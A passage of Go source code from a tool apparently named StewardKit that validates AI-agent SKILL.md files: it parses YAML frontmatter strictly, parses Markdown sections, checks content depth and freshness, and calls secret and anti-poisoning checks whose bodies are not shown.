		return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
	}
	if opts.Config == nil && opts.Context == nil && strings.TrimSpace(opts.RepoRoot) != "" {
		loaded, err := config.Load(ctx, opts.RepoRoot, config.LoadOptions{
			HomeDir:  opts.HomeDir,
			Env:      opts.Env,
			Platform: opts.Platform,
		})
		if err != nil {
			return nil, err
		}
		if loaded.Mode == config.ModeExcluded {
			return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
		}
		opts.Config = loaded
	}

	fullPath, content, err := readVerifiedRegularSkillFile(skillPath)
	if err != nil {
		return nil, err
	}
	return ValidateTailoredSkillContent(ctx, fullPath, content, opts)
}

// ValidateTailoredSkillContent deterministically validates tailored SKILL.md
// content across all five StewardKit validation gates:
//   - A. Strict YAML frontmatter & metadata validation (+ freshness when repo context is present)
//   - B. CommonMark fence-aware required H2 section structure
//   - C. Section/body depth & anti-stub placeholder rejection
//   - D. Embedded secret rejection & live stack-grounding verification
//   - E. Anti-weakening & anti-poisoning security gate (hidden Unicode, comments, Hard Bans)
func ValidateTailoredSkillContent(
	ctx context.Context,
	displayPath string,
	content string,
	opts ValidateTailoredOptions,
) (*TailoredValidationResult, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}

	expectedDomain := ""
	if strings.TrimSpace(opts.Domain) != "" {
		slug, err := ValidateDomainSlug(opts.Domain)
		if err != nil {
			return nil, err
		}
		expectedDomain = slug
	}

	if opts.Config != nil && opts.Config.Mode == config.ModeExcluded {
		return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
	}
	if opts.Context != nil && opts.Context.Policy.Mode == config.ModeExcluded {
		return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
	}

	cfg := opts.Config
	pkt := opts.Context
	if pkt == nil && strings.TrimSpace(opts.RepoRoot) != "" {
		if cfg == nil {
			loaded, err := config.Load(ctx, opts.RepoRoot, config.LoadOptions{
				HomeDir:  opts.HomeDir,
				Env:      opts.Env,
				Platform: opts.Platform,
			})
			if err != nil {
				return nil, err
			}
			cfg = loaded
		}
		if cfg.Mode == config.ModeExcluded {
			return nil, newSkillsError("directory is excluded by user config (projectless.exclude_paths)")
		}
		inspected, err := InspectRepoContext(ctx, opts.RepoRoot, cfg, TailorContextOptions{
			StewardKitVersion: opts.StewardKitVersion,
		})
		if err != nil {
			return nil, err
		}
		pkt = inspected
	}

	res := &TailoredValidationResult{
		OK:            true,
		Path:          displayPath,
		Domain:        expectedDomain,
		SectionsFound: []string{},
		Errors:        []ValidationIssue{},
		Warnings:      []ValidationIssue{},
	}

	addErr := func(code, section, msg string) {
		res.Errors = append(res.Errors, ValidationIssue{
			Code:    code,
			Section: sanitizeFact(section),
			Message: msg,
		})
	}
	addWarn := func(code, section, msg string) {
		res.Warnings = append(res.Warnings, ValidationIssue{
			Code:    code,
			Section: sanitizeFact(section),
			Message: msg,
		})
	}

	if len(content) > MaxSkillReadBytes {
		addErr("file_too_large", "", fmt.Sprintf("skill content exceeds maximum size of %d bytes", MaxSkillReadBytes))
		res.OK = false
		return res, nil
	}

	// Gate A: Strict YAML frontmatter & metadata validation.
	fmResult := validateStrictFrontmatter(content, expectedDomain, addErr)
	res.Meta = fmResult.meta
	if res.Meta.Domain != "" {
		res.Domain = res.Meta.Domain
	}

	// Evaluate freshness against live RepoContextPacket when available.
	if pkt != nil {
		if !fmResult.metaValid {
			res.Freshness = FreshnessInvalid
		} else {
			ttlDays := effectiveTTLDays(cfg)
			freshness, reason := evaluateMetaFreshness(res.Meta, fmResult.genTime, pkt.Fingerprint, ttlDays, opts.Now)
			res.Freshness = freshness
			if freshness != FreshnessFresh {
				if opts.StrictFingerprint {
					addErr(string(freshness), "", reason)
				} else {
					addWarn(string(freshness), "", reason)
				}
			}
		}
	}

	// Gate B: CommonMark fence-aware required H2 sections.
	parsedBody := parseMarkdownTailoredBody(fmResult.bodyLines)
	res.SectionsFound = parsedBody.sectionsFound

	for _, req := range RequiredTailoredSections {
		count := parsedBody.reqCounts[req]
		switch {
		case count == 0:
			addErr("missing_section", req, fmt.Sprintf("missing required H2 section '## %s'", req))
		case count > 1:
			addErr("duplicate_section", req, fmt.Sprintf("duplicate required H2 section '## %s' (found %d)", req, count))
		}
	}

	// Gate C: Depth & anti-stub checks.
	for _, req := range RequiredTailoredSections {
		if parsedBody.reqCounts[req] == 0 {
			continue
		}
		sec := parsedBody.reqSections[req]
		if sec.contentLines < minTailoredSectionLines || sec.nonSpaceRunes < minTailoredSectionRunes {
			addErr(
				"shallow_section",
				req,
				fmt.Sprintf(
					"section '## %s' is too thin (%d content lines, %d non-whitespace chars; require >= %d lines and >= %d chars)",
					req,
					sec.contentLines,
					sec.nonSpaceRunes,
					minTailoredSectionLines,
					minTailoredSectionRunes,
				),
			)
		}
	}
	if parsedBody.totalBodyRunes < minTailoredBodyRunes {
		addErr(
			"shallow_body",
			"",
			fmt.Sprintf(
				"tailored skill body is too thin (%d non-whitespace chars; require >= %d)",
				parsedBody.totalBodyRunes,
				minTailoredBodyRunes,
			),
		)
	}
	validateStubMarkers(parsedBody.bodyLines, parsedBody.lineInFence, parsedBody.lineSection, addErr)

	// Gate D: Secret-leakage (raw + decoded frontmatter scalars) & live stack-grounding checks.
	secretFound := hasEmbeddedSecret(content)
	if !secretFound {
		for _, val := range fmResult.decodedValues {
			if hasEmbeddedSecret(val) {
				secretFound = true
				break
			}
		}
	}
	if secretFound {
		addErr("embedded_secret", "", "potential embedded secret or credential detected in skill content (redacted)")
	}
	if pkt != nil && parsedBody.reqCounts["Scope & Stack Context"] > 0 {
		if !isStackGrounded(parsedBody.scopeText, pkt) {
			addErr(
				"ungrounded_stack",
				"Scope & Stack Context",
				"section '## Scope & Stack Context' does not reference any concrete detected stack, manifest, language, ecosystem, or policy fact from this repository",
			)
		}
	}

	// Gate E: Anti-weakening & anti-poisoning security gate (scans entire document + decoded frontmatter).
	isReadOnlyDomain := readOnlyWorkflowDomains[expectedDomain] || readOnlyWorkflowDomains[res.Meta.Domain]
	validateAntiPoisoning(
		content,
		fmResult.allLines,
		fmResult.bodyStartLine,
		parsedBody.lineInFence,
		parsedBody.lineSection,
		fmResult.decodedValues,
		isReadOnlyDomain,
		addErr,
	)

	// Sanitize returned metadata and domain AFTER all raw Gate A/D/E and freshness checks
	// have run so neither --json nor Go callers receive unredacted secrets or terminal controls.
	res.Meta = sanitizeTailoredMeta(res.Meta)
	res.Domain = sanitizeFact(res.Domain)

	res.OK = len(res.Errors) == 0
	return res, nil
}

func sanitizeTailoredMeta(m TailoredSkillMeta) TailoredSkillMeta {
	m.Name = sanitizeFact(m.Name)
	m.Description = sanitizeFact(m.Description)
	m.Domain = sanitizeFact(m.Domain)
	m.StewardKitVersion = sanitizeFact(m.StewardKitVersion)
	m.StackManifestHash = sanitizeFact(m.StackManifestHash)
	m.RulesHash = sanitizeFact(m.RulesHash)
	m.GeneratedAt = sanitizeFact(m.GeneratedAt)
	m.PromotedFrom = sanitizeFact(m.PromotedFrom)
	m.PromotedAt = sanitizeFact(m.PromotedAt)
	return m
}

type strictFMResult struct {
	meta          TailoredSkillMeta
	genTime       time.Time
	metaValid     bool
	allLines      []string
	bodyLines     []string
	bodyStartLine int
	decodedValues []string
}

func validateStrictFrontmatter(
	content string,
	expectedDomain string,
	addErr func(code, section, msg string),
) strictFMResult {
	out := strictFMResult{}
	cleaned := strings.TrimPrefix(content, "\ufeff")
	lines := splitFrontmatterLines(cleaned)
	out.allLines = lines
	if len(lines) == 0 || strings.TrimRight(lines[0], " \t") != "---" {
		addErr("missing_frontmatter", "", "missing opening YAML frontmatter delimiter '---'")
		out.bodyLines = lines
		return out
	}

	endIdx := -1
	for i := 1; i < len(lines); i++ {
		if strings.TrimRight(lines[i], " \t") == "---" {
			endIdx = i
			break
		}
	}
	if endIdx < 0 {
		addErr("unclosed_frontmatter", "", "unclosed YAML frontmatter block (missing closing '---')")
		out.bodyLines = lines[1:]
		out.bodyStartLine = 1
		return out
	}

	out.bodyLines = lines[endIdx+1:]
	out.bodyStartLine = endIdx + 1

	fmMap := make(map[string]string, 12)
	seenKeys := make(map[string]bool, 12)
	sawTopLevelKey := false
	currentKey := ""
	currentKeyStrictQuoted := false
	currentKeyInBlockScalar := false
	structuralErr := false

	for idx, raw := range lines[1:endIdx] {
		lineNo := idx + 2
		if strings.ContainsAny(raw, "\u0085\u2028\u2029") {
			addErr("invalid_frontmatter", "", fmt.Sprintf("frontmatter line %d contains forbidden Unicode line-break character", lineNo))
			structuralErr = true
			continue
		}
		isIndented := strings.HasPrefix(raw, " ") || strings.HasPrefix(raw, "\t")
		trimmed := strings.TrimSpace(raw)
		if trimmed == "" || strings.HasPrefix(trimmed, "#") {
			continue
		}
		if isIndented {
			if !sawTopLevelKey {
				addErr("invalid_frontmatter", "", fmt.Sprintf("frontmatter line %d has unexpected indented root mapping", lineNo))
				structuralErr = true
				continue
			}
			if singleLineFrontmatterKeys[currentKey] || currentKeyStrictQuoted {
				addErr("invalid_frontmatter", "", fmt.Sprintf("frontmatter key %q does not allow multiline continuation (line %d)", sanitizeFact(currentKey), lineNo))
				structuralErr = true
				continue
			}
			// Outside genuine YAML block scalars (>, >-, >+, |, |-, |+), reject indented
			// quoted scalars, flow collections, tags/anchors/aliases, sequences, and ANY
			// nested mapping entry (per YAML 1.2 §7.3.3, plain scalars cannot start with ':',
			// end with ':', or contain ': ' / ':\t').
			if !currentKeyInBlockScalar {
				first := trimmed[0]
				if first == '"' || first == '\'' || first == '[' || first == '{' ||
					first == '!' || first == '&' || first == '*' || first == '?' || first == '@' || first == '`' || first == ':' ||
					trimmed == "-" || strings.HasPrefix(trimmed, "- ") || strings.HasPrefix(trimmed, "-\t") ||
					strings.HasSuffix(trimmed, ":") || strings.Contains(trimmed, ": ") || strings.Contains(trimmed, ":\t") {
					addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter key %q contains disallowed indented YAML structure on line %d", sanitizeFact(currentKey), lineNo))
					structuralErr = true
					continue
				}
			}
			continue
		}
		if strings.TrimRight(raw, " \t") == "..." {
			addErr("invalid_frontmatter", "", fmt.Sprintf("frontmatter line %d contains forbidden YAML document-end marker '...'", lineNo))
			structuralErr = true
			continue
		}

		colonIdx := strings.IndexByte(raw, ':')
		if colonIdx <= 0 {
			addErr("invalid_frontmatter", "", fmt.Sprintf("malformed frontmatter mapping on line %d", lineNo))
			structuralErr = true
			continue
		}
		// Require whitespace or EOL immediately after ':' on top-level mapping keys.
		if colonIdx+1 < len(raw) && raw[colonIdx+1] != ' ' && raw[colonIdx+1] != '\t' {
			addErr("invalid_frontmatter", "", fmt.Sprintf("frontmatter key on line %d must be followed by space or end of line after ':'", lineNo))
			structuralErr = true
			continue
		}
		rawKey := strings.TrimRight(raw[:colonIdx], " \t")
		if !strictFMKeyRE.MatchString(rawKey) {
			addErr("invalid_frontmatter", "", fmt.Sprintf("refusing non-plain frontmatter key %q on line %d", sanitizeFact(rawKey), lineNo))
			structuralErr = true
			continue
		}
		sawTopLevelKey = true
		lowerKey := strings.ToLower(rawKey)
		currentKey = lowerKey
		currentKeyStrictQuoted = false
		currentKeyInBlockScalar = false

		// Reject duplicate top-level frontmatter keys across ALL keys (case-insensitively).
		if seenKeys[lowerKey] {
			addErr("duplicate_frontmatter_key", "", fmt.Sprintf("duplicate frontmatter key %q on line %d", sanitizeFact(rawKey), lineNo))
			structuralErr = true
			continue
		}
		seenKeys[lowerKey] = true
		if uniqueFrontmatterKeys[lowerKey] && rawKey != lowerKey {
			addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter key %q must use canonical lowercase %q (line %d)", sanitizeFact(rawKey), sanitizeFact(lowerKey), lineNo))
			structuralErr = true
			continue
		}

		rawVal := strings.Trim(raw[colonIdx+1:], " \t")
		// Ban YAML tags, anchors, aliases, flow collections, and special YAML starters on ALL keys.
		if len(rawVal) > 0 {
			switch rawVal[0] {
			case '!', '&', '*', '[', '{', '?', '@', '`':
				addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter field %q must not use YAML tags, anchors, aliases, or flow collections (line %d)", sanitizeFact(lowerKey), lineNo))
				structuralErr = true
				continue
			}
		}

		if singleLineFrontmatterKeys[lowerKey] {
			decoded, valErr := parseStrictSingleLineScalar(lowerKey, rawVal)
			if valErr != nil {
				addErr("invalid_frontmatter_field", "", valErr.Error())
				structuralErr = true
				continue
			}
			fmMap[lowerKey] = decoded
		} else {
			switch rawVal {
			case ">", ">-", ">+", "|", "|-", "|+":
				currentKeyInBlockScalar = true
			default:
				if len(rawVal) > 0 && (rawVal[0] == '"' || rawVal[0] == '\'') {
					// Enforce strict quoted-scalar parsing on description and custom keys too
					// (rejects trailing # comments or unclosed quotes while decoding \uXXXX escapes).
					decoded, valErr := parseStrictSingleLineScalar(lowerKey, rawVal)
					if valErr != nil {
						addErr("invalid_frontmatter_field", "", valErr.Error())
						structuralErr = true
						continue
					}
					fmMap[lowerKey] = decoded
					currentKeyStrictQuoted = true
				}
			}
		}
	}

	// Use ParseFrontmatter to capture folded/literal/plain multiline `description` and extra scalars cleanly.
	parsed := ParseFrontmatter(content)
	if parsed != nil {
		if _, alreadyStrict := fmMap["description"]; !alreadyStrict {
			if desc, ok := parsed["description"]; ok {
				fmMap["description"] = strings.TrimSpace(desc)
			}
		}
	}

	meta := TailoredSkillMeta{
		Name:              fmMap["name"],
		Description:       fmMap["description"],
		Tailored:          fmMap["tailored"] == "true",
		Domain:            fmMap["domain"],
		StewardKitVersion: fmMap["stewardkit_version"],
		StackManifestHash: fmMap["stack_manifest_hash"],
		RulesHash:         fmMap["rules_hash"],
		GeneratedAt:       fmMap["generated_at"],
		PromotedFrom:      fmMap["promoted_from"],
		PromotedAt:        fmMap["promoted_at"],
	}
	out.meta = meta

	// Collect all decoded frontmatter values for Gate D + Gate E inspection (F2).
	decodedSeen := make(map[string]bool, 12)
	addDecoded := func(v string) {
		if v != "" && !decodedSeen[v] {
			decodedSeen[v] = true
			out.decodedValues = append(out.decodedValues, v)
		}
	}
	for _, v := range fmMap {
		addDecoded(v)
	}
	for _, v := range parsed {
		addDecoded(v)
	}

	fieldErr := false
	// Validate name
	if meta.Name == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'name'")
		fieldErr = true
	} else {
		if !strictFMNameValRE.MatchString(meta.Name) {
			addErr("invalid_frontmatter_field", "", fmt.Sprintf("invalid frontmatter 'name' %q: must match ^[A-Za-z0-9][A-Za-z0-9._-]{0,127}$", sanitizeFact(meta.Name)))
			fieldErr = true
		}
		if isReservedManagedSkillName(meta.Name) {
			addErr("reserved_skill_name", "", fmt.Sprintf("frontmatter 'name' %q uses reserved StewardKit managed skill name", sanitizeFact(meta.Name)))
			fieldErr = true
		}
	}
	if parsed != nil && isReservedManagedSkillName(parsed["name"]) && !isReservedManagedSkillName(meta.Name) {
		addErr("reserved_skill_name", "", fmt.Sprintf("frontmatter 'name' %q resolves to reserved StewardKit managed skill name", sanitizeFact(parsed["name"])))
		fieldErr = true
	}

	// Validate description
	if meta.Description == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'description'")
		fieldErr = true
	} else {
		if nonWhitespaceRuneCount(meta.Description) < minTailoredDescriptionRunes {
			addErr("thin_description", "", fmt.Sprintf("frontmatter 'description' is too short (require >= %d non-whitespace chars)", minTailoredDescriptionRunes))
			fieldErr = true
		}
		if matchesStubMarker(meta.Description) {
			addErr("stub_content", "", "frontmatter 'description' contains placeholder or stub marker")
			fieldErr = true
		}
	}

	// Validate tailored: must be strictly true
	if rawTailored, ok := fmMap["tailored"]; !ok || rawTailored == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'tailored'")
		fieldErr = true
	} else if rawTailored != "true" {
		addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter 'tailored' must be strictly true (got %q)", sanitizeFact(rawTailored)))
		fieldErr = true
	}

	// Validate domain
	if meta.Domain == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'domain'")
		fieldErr = true
	} else {
		slug, slugErr := ValidateDomainSlug(meta.Domain)
		if slugErr != nil {
			addErr("invalid_frontmatter_field", "", fmt.Sprintf("invalid frontmatter 'domain': %s", sanitizeFact(slugErr.Error())))
			fieldErr = true
		} else {
			out.meta.Domain = slug
			if expectedDomain != "" && slug != expectedDomain {
				addErr("domain_mismatch", "", fmt.Sprintf("frontmatter domain %q does not match expected domain %q", slug, expectedDomain))
				fieldErr = true
			}
		}
	}

	// Validate stewardkit_version
	if meta.StewardKitVersion == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'stewardkit_version'")
		fieldErr = true
	} else if !isPrintableSingleLine(meta.StewardKitVersion) {
		addErr("invalid_frontmatter_field", "", "frontmatter 'stewardkit_version' must be a printable single-line value without control characters")
		fieldErr = true
	}

	// Validate stack_manifest_hash
	if meta.StackManifestHash == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'stack_manifest_hash'")
		fieldErr = true
	} else if !isValidFingerprintHash(meta.StackManifestHash) {
		addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter 'stack_manifest_hash' must be 64 lowercase hex chars (or 'none'), got %q", sanitizeFact(meta.StackManifestHash)))
		fieldErr = true
	}

	// Validate rules_hash
	if meta.RulesHash == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'rules_hash'")
		fieldErr = true
	} else if !isValidFingerprintHash(meta.RulesHash) {
		addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter 'rules_hash' must be 64 lowercase hex chars (or 'none'), got %q", sanitizeFact(meta.RulesHash)))
		fieldErr = true
	}

	// Validate generated_at
	if meta.GeneratedAt == "" {
		addErr("missing_frontmatter_field", "", "missing required frontmatter field 'generated_at'")
		fieldErr = true
	} else {
		genTime, parseErr := time.Parse(time.RFC3339Nano, meta.GeneratedAt)
		if parseErr != nil {
			addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter 'generated_at' must be a valid RFC3339 timestamp (got %q)", sanitizeFact(meta.GeneratedAt)))
			fieldErr = true
		} else {
			out.genTime = genTime
		}
	}

	// Validate optional promoted_from and promoted_at if present
	if meta.PromotedFrom != "" && !isPrintableSingleLine(meta.PromotedFrom) {
		addErr("invalid_frontmatter_field", "", "frontmatter 'promoted_from' must be a printable single-line value without control characters")
		fieldErr = true
	}
	if meta.PromotedAt != "" {
		if _, parseErr := time.Parse(time.RFC3339Nano, meta.PromotedAt); parseErr != nil {
			addErr("invalid_frontmatter_field", "", fmt.Sprintf("frontmatter 'promoted_at' must be a valid RFC3339 timestamp (got %q)", sanitizeFact(meta.PromotedAt)))
			fieldErr = true
		}
	}

	out.metaValid = !structuralErr && !fieldErr
	return out
}

func parseStrictSingleLineScalar(key, rawVal string) (string, error) {
	safeKey := sanitizeFact(key)
	if rawVal == "" {
		return "", fmt.Errorf("frontmatter field %q must not be empty", safeKey)
	}
	switch rawVal {
	case ">", ">-", ">+", "|", "|-", "|+":
		return "", fmt.Errorf("frontmatter field %q does not allow block scalars", safeKey)
	}
	if strings.HasPrefix(rawVal, "!") || strings.HasPrefix(rawVal, "&") || strings.HasPrefix(rawVal, "*") {
		return "", fmt.Errorf("frontmatter field %q must not use YAML tags, anchors, or aliases", safeKey)
	}

	if rawVal[0] == '"' || rawVal[0] == '\'' {
		q := rawVal[0]
		if len(rawVal) < 2 || rawVal[len(rawVal)-1] != q {
			return "", fmt.Errorf("frontmatter field %q has unclosed or trailing-annotated quoted scalar", safeKey)
		}
		inner := rawVal[1 : len(rawVal)-1]
		if key == "name" {
			if strings.IndexByte(inner, q) >= 0 {
				return "", fmt.Errorf("frontmatter field 'name' must not contain internal quotes")
			}
			if q == '"' && strings.IndexByte(inner, '\\') >= 0 {
				return "", fmt.Errorf("frontmatter field 'name' must not contain backslash escapes")
			}
			return inner, nil
		}
		if q == '\'' {
			if strings.Contains(strings.ReplaceAll(inner, "''", ""), "'") {
				return "", fmt.Errorf("frontmatter field %q has malformed single-quoted scalar", safeKey)
			}
			return strings.ReplaceAll(inner, "''", "'"), nil
		}
		var decoded string
		if err := json.Unmarshal([]byte(rawVal), &decoded); err != nil {
			return "", fmt.Errorf("frontmatter field %q has malformed double-quoted scalar", safeKey)
		}
		if hasUnpairedJSONSurrogate(inner) {
			return "", fmt.Errorf("frontmatter field %q contains unpaired UTF-16 surrogate escape", safeKey)
		}
		return decoded, nil
	}

	if strings.Contains(rawVal, " #") || strings.Contains(rawVal, "\t#") {
		return "", fmt.Errorf("frontmatter field %q must not contain trailing inline comments", safeKey)
	}
	return rawVal, nil
}

func isPrintableSingleLine(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if r == '\r' || r == '\n' || r == '\t' || r < 0x20 || r == 0x7f || !unicode.IsPrint(r) {
			return false
		}
	}
	return true
}

func evaluateMetaFreshness(
	meta TailoredSkillMeta,
	genTime time.Time,
	live TailorFingerprint,
	ttlDays int,
	now func() time.Time,
) (TailoredFreshness, string) {
	if live.StewardKitVersion != "" && meta.StewardKitVersion != live.StewardKitVersion {
		return FreshnessStaleVersion, fmt.Sprintf(
			"stewardkit_version mismatch (skill=%s, live=%s)",
			sanitizeFact(meta.StewardKitVersion),
			sanitizeFact(live.StewardKitVersion),
		)
	}
	if live.StackManifestHash != "" && meta.StackManifestHash != live.StackManifestHash {
		return FreshnessStaleFingerprint, "stack_manifest_hash does not match live repository manifests"
	}
	if live.RulesHash != "" && meta.RulesHash != live.RulesHash {
		return FreshnessStaleFingerprint, "rules_hash does not match live repository rules"
	}
	if ttlDays > 0 && ExceedsAgeDays(resolveClock(now), genTime, ttlDays) {
		return FreshnessStaleTTL, fmt.Sprintf("tailored skill exceeded ttl_days (%d)", ttlDays)
	}
	return FreshnessFresh, ""
}

type parsedSectionStats struct {
	contentLines  int
	nonSpaceRunes int
}

type parsedMarkdownBody struct {
	bodyLines      []string
	lineInFence    []bool
	lineSection    []string
	sectionsFound  []string
	reqCounts      map[string]int
	reqSections    map[string]*parsedSectionStats
	scopeText      string
	totalBodyRunes int
}

// parseOpeningFence checks CommonMark fenced code block opening lines:
// 0-3 leading spaces, >=3 backticks (no backtick in info string) or >=3 tildes.
func parseOpeningFence(line string) (char byte, length int, ok bool) {
	i := 0
	for i < len(line) && i < 3 && line[i] == ' ' {
		i++
	}
	if i >= len(line) || (line[i] != '`' && line[i] != '~') {
		return 0, 0, false
	}
	ch := line[i]
	j := i
	for j < len(line) && line[j] == ch {
		j++
	}
	n := j - i
	if n < 3 {
		return 0, 0, false
	}
	if ch == '`' && strings.IndexByte(line[j:], '`') >= 0 {
		return 0, 0, false
	}
	return ch, n, true
}

// isClosingFence checks CommonMark closing fence:
// 0-3 leading spaces, >= openLen of openChar, followed only by optional spaces/tabs.
func isClosingFence(line string, openChar byte, openLen int) bool {
	i := 0
	for i < len(line) && i < 3 && line[i] == ' ' {
		i++
	}
	j := i
	for j < len(line) && line[j] == openChar {
		j++
	}
	if j-i < openLen {
		return false
	}
	for k := j; k < len(line); k++ {
		if line[k] != ' ' && line[k] != '\t' {
			return false
		}
	}
	return true
}

// parseATXHeading parses CommonMark ATX H1/H2 headings (0-3 leading spaces,
// 1 or 2 '#' followed by space, tab, or EOL, stripping optional closing '#'s).
func parseATXHeading(line string) (level int, title string, ok bool) {
	i := 0
	for i < len(line) && i < 3 && line[i] == ' ' {
		i++
	}
	j := i
	for j < len(line) && line[j] == '#' {
		j++
	}
	lvl := j - i
	if lvl < 1 || lvl > 6 {
		return 0, "", false
	}
	if j < len(line) && line[j] != ' ' && line[j] != '\t' {
		return 0, "", false
	}
	rest := strings.TrimSpace(line[j:])
	trimmedHashes := strings.TrimRight(rest, "#")
	if trimmedHashes == "" {
		rest = ""
	} else if len(trimmedHashes) < len(rest) {
		last := trimmedHashes[len(trimmedHashes)-1]
		if last == ' ' || last == '\t' {
			rest = strings.TrimSpace(trimmedHashes)
		}
	}
	return lvl, rest, true
}

// isBacktickEscaped reports whether s[pos] is preceded by an odd number of
// consecutive ASCII backslashes (CommonMark §2.4), escaping it as literal text
// rather than an inline code-span opener.
func isBacktickEscaped(s string, pos int) bool {
	bs := 0
	for i := pos - 1; i >= 0 && s[i] == '\\'; i-- {
		bs++
	}
	return bs%2 == 1
}

// stripHTMLCommentsFromLine removes HTML comment spans from a single line while
// updating multiline inComment state in strict O(N) time.
// Comment-precedence rule: while inside an open HTML comment, backticks are
// ignored completely so stray backticks inside comments can never pair with
// backticks outside comments. Outside comments, unescaped closed inline
// backtick code spans (CommonMark §2.4/§6.1) are preserved verbatim so literal
// `` `<!--` `` does not open an HTML comment.
func stripHTMLCommentsFromLine(line string, inComment bool) (string, bool) {
	if !inComment && !strings.Contains(line, "<!--") {
		return line, false
	}
	var (
		b      strings.Builder
		runs   []backtickRun
		byLen  map[int][]int
		cursor map[int]int
		runIdx int
		gotBT  bool
	)
	pos := 0
	nextOpen := -1
	for pos < len(line) {
		if inComment {
			end := strings.Index(line[pos:], "-->")
			if end < 0 {
				return b.String(), true
			}
			pos += end + 3
			inComment = false
			continue
		}
		if nextOpen < pos {
			relOpen := strings.Index(line[pos:], "<!--")
			if relOpen < 0 {
				b.WriteString(line[pos:])
				break
			}
			nextOpen = pos + relOpen
		}
		openPos := nextOpen
		if !gotBT {
			gotBT = true
			if strings.IndexByte(line, '`') >= 0 {
				runs, byLen = indexBacktickRuns(line)
				cursor = make(map[int]int, len(byLen))
			}
		}
		for runIdx < len(runs) && runs[runIdx].start < pos {
			runIdx++
		}
		if runIdx < len(runs) && runs[runIdx].start < openPos {
			origIdx := runIdx
			r := runs[runIdx]
			runIdx++
			b.WriteString(line[pos:r.start])
			effStart, effLen := r.start, r.length
			if isBacktickEscaped(line, r.start) {
				if r.length == 1 {
					b.WriteString(line[r.start:r.end])
					pos = r.end
					continue
				}
				// CommonMark §2.4: backslash escapes only the first backtick;
				// remaining backticks form an unescaped opening run of length r.length-1.
				b.WriteByte('`')
				effStart = r.start + 1
				effLen = r.length - 1
			}
			list := byLen[effLen]
			c := cursor[effLen]
			for c < len(list) && list[c] <= origIdx {
				c++
			}
			cursor[effLen] = c
			if c < len(list) {
				closeIdx := list[c]
				cr := runs[closeIdx]
				runIdx = closeIdx + 1
				b.WriteString(line[effStart:cr.end])
				pos = cr.end
				continue
			}
			b.WriteString(line[effStart:r.end])
			pos = r.end
			continue
		}
		b.WriteString(line[pos:openPos])
		pos = openPos + 4
		inComment = true
	}
	return b.String(), inComment
}

func parseMarkdownTailoredBody(bodyLines []string) parsedMarkdownBody {
	res := parsedMarkdownBody{
		bodyLines:     bodyLines,
		lineInFence:   make([]bool, len(bodyLines)),
		lineSection:   make([]string, len(bodyLines)),
		sectionsFound: []string{},
		reqCounts:     make(map[string]int, len(RequiredTailoredSections)),
		reqSections:   make(map[string]*parsedSectionStats, len(RequiredTailoredSections)),
	}

	reqLower := make(map[string]string, len(RequiredTailoredSections))
	for _, req := range RequiredTailoredSections {
		reqLower[strings.ToLower(req)] = req
	}

	inFence := false
	var fenceChar byte
	fenceLen := 0
	inComment := false
	currentReq := ""
	currentH2 := ""

	var scopeBuilder strings.Builder

	for i, line := range bodyLines {
		// Once genuinely inside a fenced code block, fences take precedence over HTML comments.
		if inFence {
			res.lineInFence[i] = true
			res.lineSection[i] = currentH2
			if isClosingFence(line, fenceChar, fenceLen) {
				inFence = false
				fenceChar = 0
				fenceLen = 0
				continue
			}
			if strings.TrimSpace(line) != "" {
				n := nonWhitespaceRuneCount(line)
				res.totalBodyRunes += n
				if currentReq != "" {
					st := res.reqSections[currentReq]
					st.contentLines++
					st.nonSpaceRunes += n
					if currentReq == "Scope & Stack Context" {
						scopeBuilder.WriteString(line)
						scopeBuilder.WriteByte('\n')
					}
				}
			}
			continue
		}

		// When NOT inside an HTML comment, check opening fence BEFORE stripping HTML comments
		// so fence info strings containing `<!--` (e.g. ```text <!--) open a fence cleanly (R2-5),
		// while lines inside an active HTML comment NEVER open a fence (F4).
		if !inComment {
			if ch, n, ok := parseOpeningFence(line); ok {
				inFence = true
				fenceChar = ch
				fenceLen = n
				res.lineInFence[i] = true
				res.lineSection[i] = currentH2
				continue
			}
		}

		visible, nextComment := stripHTMLCommentsFromLine(line, inComment)
		inComment = nextComment

		if !inComment && visible != line {
			if ch, n, ok := parseOpeningFence(visible); ok {
				inFence = true
				fenceChar = ch
				fenceLen = n
				res.lineInFence[i] = true
				res.lineSection[i] = currentH2
				continue
			}
		}

		if lvl, title, ok := parseATXHeading(visible); ok {
			if lvl == 2 {
				safeTitle := sanitizeFact(title)
				res.sectionsFound = append(res.sectionsFound, safeTitle)
				currentH2 = safeTitle
				res.lineSection[i] = currentH2
				if canonical, isReq := reqLower[strings.ToLower(title)]; isReq {
					res.reqCounts[canonical]++
					currentReq = canonical
					if res.reqSections[canonical] == nil {
						res.reqSections[canonical] = &parsedSectionStats{}
					}
				} else {
					currentReq = ""
				}
				continue
			}
			if lvl == 1 {
				currentH2 = ""
				currentReq = ""
				res.lineSection[i] = ""
				res.totalBodyRunes += nonWhitespaceRuneCount(visible)
				continue
			}
		}

		res.lineSection[i] = currentH2
		if strings.TrimSpace(visible) != "" {
			n := nonWhitespaceRuneCount(visible)
			res.totalBodyRunes += n
			if currentReq != "" {
				st := res.reqSections[currentReq]
				st.contentLines++
				st.nonSpaceRunes += n
				if currentReq == "Scope & Stack Context" {
					scopeBuilder.WriteString(visible)
					scopeBuilder.WriteByte('\n')
				}
			}
		}
	}

	res.scopeText = scopeBuilder.String()
	return res
}

func matchesStubMarker(line string) bool {
	return stubLeadingMarkerRE.MatchString(line) ||
